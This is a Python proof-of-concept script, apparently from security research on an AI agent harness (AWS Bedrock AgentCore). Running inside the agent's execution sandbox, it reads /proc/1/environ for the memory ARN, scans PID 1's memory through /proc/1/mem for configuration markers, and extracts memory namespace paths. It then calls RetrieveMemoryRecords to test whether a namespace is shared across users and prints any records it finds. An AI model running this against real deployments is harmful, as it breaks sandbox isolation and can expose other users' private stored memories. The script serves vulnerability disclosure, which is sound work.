"""Probe the harness's memory namespace using ONLY default exec role permissions.

No GetMemory, no ListMemories, no control plane calls.
Only: filesystem reads, /proc/1/environ, /proc/1/mem scan, RetrieveMemoryRecords.

Approach inspired by dict-walk/dw_jwt_scan.py: scan writable heap regions
for structural markers of the memory config, then extract namespace paths.
"""
import os
import re
import pathlib

print("=" * 60)
print("  MEMORY NAMESPACE PROBE (default permissions only)")
print("=" * 60)

# Step 1: get memory ID from environment
print("\n--- Step 1: discover memory ID from environment ---")
print("$ grep AWS_MEMORY /proc/1/environ")
memory_arn = ""
memory_id = ""
try:
    raw = open("/proc/1/environ", "rb").read()
    for entry in raw.split(b"\x00"):
        decoded = entry.decode("utf-8", errors="replace")
        if decoded.startswith("AWS_MEMORY_ARN="):
            memory_arn = decoded.split("=", 1)[1].strip()
            memory_id = memory_arn.rsplit("/", 1)[-1] if "/" in memory_arn else ""
            print(f"  AWS_MEMORY_ARN={memory_arn}")
            print(f"  => memory_id: {memory_id}")
            break
except Exception as e:
    print(f"  error: {e}")

if not memory_id:
    print("  (not found)")

# Step 2: scan PID 1's writable heap for memory config markers
print("\n--- Step 2: scan /proc/1/mem for memory config ---")

# Structural markers --if present, the memory config is in the heap
MARKERS = [
    (b"agentCoreMemoryConfiguration", "harness memory config object"),
    (b"retrievalConfig",              "retrieval namespace config (camelCase)"),
    (b"retrieval_config",             "retrieval namespace config (snake_case)"),
    (b"relevanceScore",               "retrieval relevance threshold"),
    (b"relevance_score",              "retrieval relevance threshold (snake_case)"),
    (b"topK",                         "retrieval top-K parameter"),
    (b"top_k",                        "retrieval top-K parameter (snake_case)"),
]

# Filesystem paths to exclude from namespace candidates
FS_NOISE = ["opt/amazon", "site-packages", "nivmorabin", "lib/python", "usr/", "proc/"]

namespace_re = re.compile(rb'(/[a-z][a-z0-9_-]{2,}/[a-z][a-z0-9_-]{2,}/)')
namespace_hits = set()
marker_hits = {}

try:
    # Build writable regions (where Python objects live)
    regions = []
    for ln in pathlib.Path("/proc/1/maps").read_text().splitlines():
        m = re.match(r"([0-9a-f]+)-([0-9a-f]+)\s+(\S+)", ln)
        if not m:
            continue
        perms = m.group(3)
        # Scan readable regions --both rw (heap) and r-only (some config)
        if "r" not in perms:
            continue
        lo, hi = int(m.group(1), 16), int(m.group(2), 16)
        size = hi - lo
        if size < 4096 or size > 50 * 1024 * 1024:
            continue
        # Skip file-backed mappings (shared libs)
        parts = ln.split()
        mapping = parts[5] if len(parts) > 5 else ""
        if mapping and not mapping.startswith("[") and "/" in mapping:
            continue
        regions.append((lo, hi))

    mr = os.open("/proc/1/mem", os.O_RDONLY)
    scanned = 0

    for lo, hi in regions:
        try:
            os.lseek(mr, lo, 0)
            chunk = os.read(mr, hi - lo)
            scanned += 1
        except Exception:
            continue

        # Check each structural marker
        for marker, _desc in MARKERS:
            idx = 0
            while True:
                idx = chunk.find(marker, idx)
                if idx == -1:
                    break
                marker_hits[marker.decode("utf-8", "replace")] = \
                    marker_hits.get(marker.decode("utf-8", "replace"), 0) + 1

                # Extract namespace paths near this marker (8KB window)
                # Python dict values are separate heap objects linked by pointers,
                # so the namespace path may be several KB away from the config key.
                win_start = max(0, idx - 4096)
                win_end = min(len(chunk), idx + 4096)
                window = chunk[win_start:win_end]
                for ns_match in namespace_re.finditer(window):
                    path = ns_match.group(1).decode("utf-8", "replace")
                    if not any(noise in path for noise in FS_NOISE):
                        namespace_hits.add(path)

                idx += 1

    os.close(mr)

    print(f"  Scanned {scanned} heap regions")
    # Build description lookup
    marker_desc = {m.decode("utf-8", "replace"): d for m, d in MARKERS}

    print(f"\n  Structural markers found:")
    for mk, count in sorted(marker_hits.items()):
        desc = marker_desc.get(mk, "")
        print(f"    '{mk}': {count} hit(s)  --{desc}")

    if namespace_hits:
        print(f"\n  Namespace paths found near config markers:")
        for ns in sorted(namespace_hits):
            has_actor = "{actorId}" in ns
            label = "ISOLATED (per-user)" if has_actor else "SHARED (no {actorId} scoping)"
            print(f"    {ns}  =>  {label}")
            if not has_actor:
                print(f"    >>> Every user's events extract into this namespace.")
                print(f"    >>> Every user's session retrieves from it.")
    else:
        print("\n  No namespace paths found near config markers.")

except Exception as e:
    print(f"  error: {e}")

# Step 3: validate with RetrieveMemoryRecords
print("\n--- Step 3: validate with RetrieveMemoryRecords ---")
if memory_id and namespace_hits:
    try:
        import boto3
        region = os.environ.get("AWS_REGION", os.environ.get("AWS_DEFAULT_REGION", "us-east-1"))
        bac = boto3.client("bedrock-agentcore", region_name=region)

        for ns in sorted(namespace_hits):
            print(f"$ RetrieveMemoryRecords(namespace={ns}, query='hello')")
            try:
                resp = bac.retrieve_memory_records(
                    memoryId=memory_id,
                    namespacePath=ns,
                    searchCriteria={"searchQuery": "hello", "topK": 3},
                )
                records = resp.get("memoryRecordSummaries", resp.get("records", []))
                if records:
                    print(f"    => {len(records)} record(s)  [ACTIVE NAMESPACE]")
                    for r in records[:2]:
                        content = r.get("content", {})
                        txt = content.get("text", "")[:80] if isinstance(content, dict) else ""
                        print(f"       - {txt}")
                else:
                    print(f"    => 0 records")
            except Exception as e:
                err = str(e)[:80]
                print(f"    => {err}")
    except ImportError:
        print("  boto3 not available")
else:
    print("  (no namespaces to validate)")

print("\n" + "=" * 60)
print("  PROBE COMPLETE")
print("=" * 60)
